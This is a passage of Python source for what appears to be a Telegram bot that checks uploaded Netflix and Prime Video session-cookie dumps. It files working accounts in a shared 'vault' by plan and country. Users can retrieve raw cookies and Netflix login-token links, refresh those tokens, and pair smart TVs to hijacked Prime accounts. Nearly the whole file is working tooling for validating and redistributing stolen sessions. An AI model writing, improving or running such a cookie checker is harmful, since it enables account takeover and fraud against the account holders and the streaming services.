                    f"Checked {status.done} — dead {status.bad}, free {status.free}, "
                    f"errors {status.errors}.")
            if reasons:
                text += "\n\n<b>Sample reasons</b>\n" + "\n".join("• " + esc(r) for r in reasons)
            send_message(chat_id, text)
            return

        zip_path = os.path.join(job_dir, f"{svc}_hits_{os.path.basename(job_dir)}.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for name in sorted(os.listdir(out_dir)):
                zf.write(os.path.join(out_dir, name), name)
        send_document(chat_id, zip_path,
                      f"📦 <b>{SERVICE_LABEL[svc]}</b>\n✅ {status.hits} hit(s)\n"
                      f"⬜ {status.free} free\n⛔ {status.bad} dead\n⚠️ {status.errors} error")
        send_message(chat_id, "✨ Open the vault to log in:",
                     [[{"text": "📂 Browse accounts", "callback_data": f"v|{svc}|all|0"}]])
    except Exception:
        log("run_job crashed:\n" + traceback.format_exc())
        send_message(chat_id, "❌ Job crashed:\n<code>"
                     + esc(traceback.format_exc()[-400:]) + "</code>")
    finally:
        with _jobs_lock:
            ACTIVE_JOBS = max(0, ACTIVE_JOBS - 1)


def build_tasks(content, svc):
    tasks = []
    if svc == "nf":
        for b in extract_netflix_cookie_bundles(content):
            if has_required_netflix_cookies(b["cookies"]):
                tasks.append({"cookies": b["cookies"],
                              "netscape": b["netscape_text"],
                              "raw": b["netscape_text"]})
    else:
        for block in re.split(r"\n\s*\n|\n\s*={3,}\s*\n", content.replace("\r\n", "\n")):
            block = block.strip()
            if not block:
                continue
            c = pv_cookies_from_text(block)
            if c:
                tasks.append({"cookies": c, "netscape": block, "raw": block})
    return tasks


def handle_document(chat_id, doc):
    name = doc.get("file_name") or "upload.txt"
    ext = os.path.splitext(name)[1].lower()
    if ext not in ALLOWED_EXTS:
        send_message(chat_id, "❌ Only <b>.txt</b>, <b>.zip</b> or <b>.rar</b> are accepted.")
        return
    if (doc.get("file_size") or 0) > MAX_UPLOAD_BYTES:
        send_message(chat_id, f"❌ Too large. Limit is {MAX_UPLOAD_MB} MB.")
        return
    svc = PENDING.get(chat_id, {}).get("svc")
    if not svc:
        send_message(chat_id, "Pick a service first:", [[
            {"text": "🔴 Netflix", "callback_data": "s|nf"},
            {"text": "🔵 Prime Video", "callback_data": "s|pv"}]])
        return

    job_dir = os.path.join(JOBS_DIR, new_job_id())
    in_dir = os.path.join(job_dir, "in")
    os.makedirs(in_dir, exist_ok=True)
    local = os.path.join(in_dir, name)
    try:
        download_file(doc.get("file_id"), local)
    except Exception as exc:
        send_message(chat_id, f"❌ Download failed: {esc(exc)}")
        return

    try:
        files = unpack_archive(local, os.path.join(in_dir, "x"))
    except ValueError as exc:
        send_message(chat_id, f"❌ {esc(str(exc))}")
        return

    tasks, batch = [], set()
    for path in files:
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as fh:
                content = fh.read()
        except Exception:
            continue
        for task in build_tasks(content, svc):
            fp = fingerprint(svc, task["cookies"])
            if fp in batch:
                continue
            batch.add(fp)
            tasks.append(task)

    if not tasks:
        send_message(chat_id, "❌ No usable cookies found.\n"
                              "Netscape export, JSON export or one "
                              "<code>name=value; …</code> line per cookie.")
        return

    vault = vault_fps(chat_id, svc)
    seen = load_seen(svc)
    fresh, dupes = [], 0
    for task in tasks:
        fp = fingerprint(svc, task["cookies"])
        if fp in vault or fp in seen:
            dupes += 1
            continue
        vault.add(fp)
        fresh.append(task)

    if not fresh:
        send_message(chat_id, f"ℹ️ All <b>{dupes}</b> cookies are already known. /resetseen")
        return

    add_seen(svc, [fingerprint(svc, t["cookies"]) for t in fresh])
    send_message(chat_id, f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]}</b>\n"
                          f"📥 {len(fresh)} queued\n♻️ {dupes} skipped\n"
                          f"⚡ {min(THREADS, len(fresh))} threads")
    threading.Thread(target=run_job, args=(chat_id, svc, fresh, job_dir),
                     daemon=True).start()


# ======================================================================
# UI
# ======================================================================
PENDING = {}


def is_admin(chat_id):
    return (not ADMIN_CHAT_IDS) or str(chat_id) in ADMIN_CHAT_IDS


def main_menu(chat_id):
    rows = [[{"text": "🔴 Netflix", "callback_data": "s|nf"},
             {"text": "🔵 Prime Video", "callback_data": "s|pv"}],
            [{"text": "📂 Netflix accounts", "callback_data": "v|nf|all|0"},
             {"text": "📂 Prime accounts", "callback_data": "v|pv|all|0"}]]
    if is_admin(chat_id):
        rows.append([{"text": "♻️ Reset seen DB", "callback_data": "r|all"},
                     {"text": "📊 Stats", "callback_data": "z|"}])
    return rows


def vault_rows(chat_id, svc, plan, page):
    items = load_vault(chat_id, svc)
    plans = [p for p in PLAN_ORDER + ["extra_member_premium", "prime"]
             if any(i.get("plan") == p for i in items)]
    rows = []
    if plans:
        rows.append([{"text": ("• " if plan == p else "") + PLAN_LABEL.get(p, p),
                      "callback_data": f"v|{svc}|{p}|0"} for p in plans])
    rows.append([{"text": "• All" if plan == "all" else "All",
                  "callback_data": f"v|{svc}|all|0"}])
    filtered = [i for i in items if plan == "all" or i.get("plan") == plan]
    start = page * 10
    for off, item in enumerate(filtered[start:start + 10]):
        rows.append([{"text": f"{item.get('plan_label', '?')} | {item.get('country', 'XX')}",
                      "callback_data": f"a|{svc}|{start + off}"}])
    nav = []
    if page > 0:
        nav.append({"text": "◀️ Prev", "callback_data": f"v|{svc}|{plan}|{page - 1}"})
    if start + 10 < len(filtered):
        nav.append({"text": "Next ▶️", "callback_data": f"v|{svc}|{plan}|{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([{"text": "🏠 Menu", "callback_data": "m|"}])
    return rows, len(filtered)


def render_vault(chat_id, svc, plan, page):
    rows, total = vault_rows(chat_id, svc, plan, page)
    if total == 0:
        return (f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]} vault</b>\n\n"
                "Empty. Ask an admin to run a check."), rows
    return (f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]} vault</b>\n{total} account(s)\n\n"
            "Tap one to view."), rows


def account_card(chat_id, svc, idx):
    items = load_vault(chat_id, svc)
    if idx < 0 or idx >= len(items):
        return "❌ Account not found.", [[{"text": "🏠 Menu", "callback_data": "m|"}]]
    it = items[idx]
    state = "✅ fresh" if token_valid(it) else ("♻️ expired" if it.get("nftoken") else "—")
    text = (f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]} account</b>\n\n"
            f"📦 Plan: <b>{esc(it.get('plan_label', '-'))}</b>\n"
            f"🌍 Country: <b>{esc(it.get('country', 'XX'))}</b>\n"
            f"📧 Login: <code>{esc(mask(it.get('email')))}</code>\n"
            f"🔑 NFToken: {state}\n🗓 Added: {esc(it.get('added', '-'))}\n"
            f"🆔 <code>{esc((it.get('fp') or '')[:12])}</code>")
    rows = [[{"text": "🔐 Get cookie + links", "callback_data": f"k|{svc}|{idx}"}]]
    rows.append([{"text": "♻️ Refresh NFToken", "callback_data": f"g|{svc}|{idx}"}]
                if svc == "nf" else
                [{"text": "📺 Activate TV", "callback_data": f"t|{svc}|{idx}"}])
    rows.append([{"text": "⬅️ Back", "callback_data": f"v|{svc}|all|0"},
                 {"text": "🏠 Menu", "callback_data": "m|"}])
    return text, rows


def cmd_start(chat_id, user):
    name = esc(user.get("first_name") or user.get("username") or "there")
    role = "admin — checks enabled" if is_admin(chat_id) else "guest — browsing only"
    text = f"👋 Welcome <b>{name}</b>\n\n🔖 Role: {role}\n\n🗝 Both vaults are open to you."
    if is_admin(chat_id):
        text += "\n\n📤 Pick a service, then send <b>.txt</b>, <b>.zip</b> or <b>.rar</b>."
    send_message(chat_id, text, main_menu(chat_id))


# ======================================================================
# ROUTER
# ======================================================================
def on_callback(cb):
    chat_id = cb["message"]["chat"]["id"]
    mid = cb["message"]["message_id"]
    parts = (cb.get("data") or "").split("|")
    kind = parts[0]
    answer_cb(cb["id"])

    if kind == "nop":
        return
    if kind == "m":
        edit_message(chat_id, mid, "🏠 <b>Menu</b>", main_menu(chat_id))
    elif kind == "z":
        edit_message(chat_id, mid, f"📊 Netflix <b>{len(load_vault(chat_id, 'nf'))}</b>\n"
                                   f"📊 Prime <b>{len(load_vault(chat_id, 'pv'))}</b>\n"
                                   f"⚡ Threads <b>{THREADS}</b>\n🏃 Jobs <b>{ACTIVE_JOBS}</b>",
                     main_menu(chat_id))
    elif kind == "r":
        if not is_admin(chat_id):
            return
        reset_seen(None)
        edit_message(chat_id, mid, "♻️ Duplicate history cleared.", main_menu(chat_id))
    elif kind == "s":
        svc = parts[1]
        PENDING.setdefault(chat_id, {})["svc"] = svc
        text = (f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]}</b> selected.\n\n"
                + ("📤 Send .txt / .zip / .rar." if is_admin(chat_id)
                   else "🔒 Checking is admin-only."))
        edit_message(chat_id, mid, text,
                     [[{"text": "📂 Open vault", "callback_data": f"v|{svc}|all|0"},
                       {"text": "🏠 Menu", "callback_data": "m|"}]])
    elif kind == "v":
        svc, plan = parts[1], (parts[2] if len(parts) > 2 else "all")
        page = int(parts[3]) if len(parts) > 3 and parts[3].isdigit() else 0
        text, rows = render_vault(chat_id, svc, plan, page)
        edit_message(chat_id, mid, text, rows)
    elif kind == "a":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        text, rows = account_card(chat_id, svc, idx)
        edit_message(chat_id, mid, text, rows)
    elif kind == "g":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        edit_message(chat_id, mid, "♻️ Regenerating NFToken…")
        _token, err = ensure_nftoken(chat_id, svc, idx)
        text, rows = account_card(chat_id, svc, idx)
        edit_message(chat_id, mid,
                     ("❌ " + esc(err) + "\n\n" if err else "✨ Token refreshed.\n\n") + text, rows)
    elif kind == "k":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        items = load_vault(chat_id, svc)
        if idx >= len(items):
            return
        it = items[idx]
        token = it.get("nftoken") or ""
        if svc == "nf" and not token_valid(it):
            send_message(chat_id, "♻️ Token expired — generating a new one…")
            token, err = ensure_nftoken(chat_id, svc, idx)
            if err:
                send_message(chat_id, f"⚠️ {esc(err)}")
        send_message(chat_id, f"<pre>{esc(it.get('payload', ''))}</pre>")
        if svc == "nf":
            links = build_nftoken_links(token, "both") if token else []
            body = "\n".join(f"▸ {l}: {u}" for l, u in links) or "▸ https://www.netflix.com/login"
        else:
            body = "▸ https://www.amazon.com/gp/video/settings"
        send_message(chat_id, "🔗 <b>Links</b>\n" + body,
                     [[{"text": "⬅️ Back", "callback_data": f"a|{svc}|{idx}"}]], preview=True)
    elif kind == "t":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        PENDING.setdefault(chat_id, {})["tv"] = (svc, idx)
        send_message(chat_id, "📺 Send the <b>6-character</b> TV code.")


def on_message(msg):
    chat_id = msg["chat"]["id"]
    user = msg.get("from") or {}
    text = (msg.get("text") or "").strip()

    if "document" in msg:
        if not is_admin(chat_id):
            send_message(chat_id, "⛔ Checking is admin-only. Browsing is open:",
                         [[{"text": "📂 Netflix", "callback_data": "v|nf|all|0"},
                           {"text": "📂 Prime", "callback_data": "v|pv|all|0"}]])
            return
        handle_document(chat_id, msg["document"])
        return

    if text.startswith("/"):
        cmd = text.split()[0].lower().lstrip("/").split("@")[0]
        if cmd in ("start", "menu"):
            cmd_start(chat_id, user)
        elif cmd == "help":
            send_message(chat_id, "▸ /start ▸ /netflix ▸ /prime ▸ /accounts\n"
                                  "▸ /resetseen ▸ /resetsvc nf|pv ▸ /stats ▸ /ping",
                         main_menu(chat_id))
        elif cmd == "netflix":
            PENDING.setdefault(chat_id, {})["svc"] = "nf"
            send_message(chat_id, "🔴 Netflix selected. 📤 Send .txt / .zip / .rar.")
        elif cmd == "prime":
            PENDING.setdefault(chat_id, {})["svc"] = "pv"
            send_message(chat_id, "🔵 Prime selected. 📤 Send .txt / .zip / .rar.")
        elif cmd == "accounts":
            send_message(chat_id, "📂 Choose a vault:", [[
                {"text": "🔴 Netflix", "callback_data": "v|nf|all|0"},
                {"text": "🔵 Prime", "callback_data": "v|pv|all|0"}]])
        elif cmd == "resetseen":
            send_message(chat_id, f"♻️ Cleared ({reset_seen(None)} file(s)).", main_menu(chat_id))
        elif cmd == "resetsvc":
            arg = text.split()[1].lower() if len(text.split()) > 1 else ""
            if arg in ("nf", "netflix"):
                send_message(chat_id, f"♻️ Netflix cleared ({reset_seen('nf')}).")
            elif arg in ("pv", "prime"):
                send_message(chat_id, f"♻️ Prime cleared ({reset_seen('pv')}).")
            else:
                send_message(chat_id, "Usage: /resetsvc nf  or  /resetsvc pv")
        elif cmd == "stats":
            send_message(chat_id, f"📊 Netflix <b>{len(load_vault(chat_id, 'nf'))}</b>\n"
                                  f"📊 Prime <b>{len(load_vault(chat_id, 'pv'))}</b>\n"
                                  f"⚡ Threads <b>{THREADS}</b>\n🏃 Jobs <b>{ACTIVE_JOBS}</b>\n"
                                  f"⏱ Uptime <b>{int(time.time() - START_TS)}s</b>",
                         main_menu(chat_id))
        elif cmd == "ping":
            send_message(chat_id, "🏓 pong")
        else:
            send_message(chat_id, "❓ Unknown command. /help")
        return

    pending = PENDING.get(chat_id) or {}
    if pending.get("tv") and text:
        svc, idx = pending.pop("tv")
        items = load_vault(chat_id, svc)
        if idx >= len(items):
            send_message(chat_id, "❌ Account vanished.")
            return
        send_message(chat_id, f"📺 Pairing <code>{esc(text)}</code>…")
        res = pair_smart_tv(pv_cookies_from_text(items[idx].get("payload", "")), text)
        send_message(chat_id, "✅ TV activated." if res.get("success")
                     else f"❌ {esc(res.get('error', 'failed'))}")


# ======================================================================
# BOOT
# ======================================================================
def boot_report():
    log("=" * 60)
    log(f"python      : {sys.version.split()[0]}")
    log(f"data dir    : {DATA_DIR} (writable={DATA_OK})")
    log(f"threads     : {THREADS} (max {MAX_THREADS})")
    log(f"proxies     : {len(PROXIES)} (direct mode)")
    log(f"extractors  : zip=yes rar={','.join(RAR_TOOLS) or 'none'}")
    log(f"token       : {'set' if BOT_TOKEN else 'MISSING'}")
    log(f"admins      : {len(ADMIN_CHAT_IDS) or 'open'}")
    log(f"port        : {PORT}")
    log("=" * 60)


def set_commands():
    api("setMyCommands", commands=[
        {"command": "start", "description": "Main menu"},
        {"command": "netflix", "description": "Check Netflix"},
        {"command": "prime", "description": "Check Prime Video"},
        {"command": "accounts", "description": "Browse vault"},
        {"command": "resetseen", "description": "Clear duplicate history"},
        {"command": "stats", "description": "Bot status"},
        {"command": "help", "description": "Help"},
    ])


def main():
    start_health_server()
    boot_report()
    if not DATA_OK:
        log("data dir broken — running in /tmp")
    while True:
        if not BOT_TOKEN:
            log("waiting for BOT_TOKEN…")
            time.sleep(30)
            continue
        try:
            me = api("getMe")
            if me:
                log(f"bot online as @{me.get('username')} (id {me.get('id')})")
                set_commands()
                break
            log("getMe failed, retrying in 15s")
        except Exception as exc:
            log(f"getMe error: {exc}")
        time.sleep(15)

    offset = 0
    backoff = 1.0
    while True:
        try:
            updates = api("getUpdates", offset=offset, timeout=25,
                          allowed_updates=["message", "callback_query"])
            if updates is None:
                time.sleep(backoff)
                backoff = min(backoff * 2, 15)
                continue
            backoff = 1.0
            for upd in updates:
                offset = upd["update_id"] + 1
                try:
                    if "callback_query" in upd:
                        on_callback(upd["callback_query"])
                    elif "message" in upd:
                        on_message(upd["message"])
                except Exception:
                    log("handler error:\n" + traceback.format_exc())
        except KeyboardInterrupt:
            break
        except Exception as exc:
            log(f"poll loop: {type(exc).__name__}: {exc}")
            time.sleep(backoff)
            backoff = min(backoff * 2, 15)


if __name__ == "__main__":
    main()
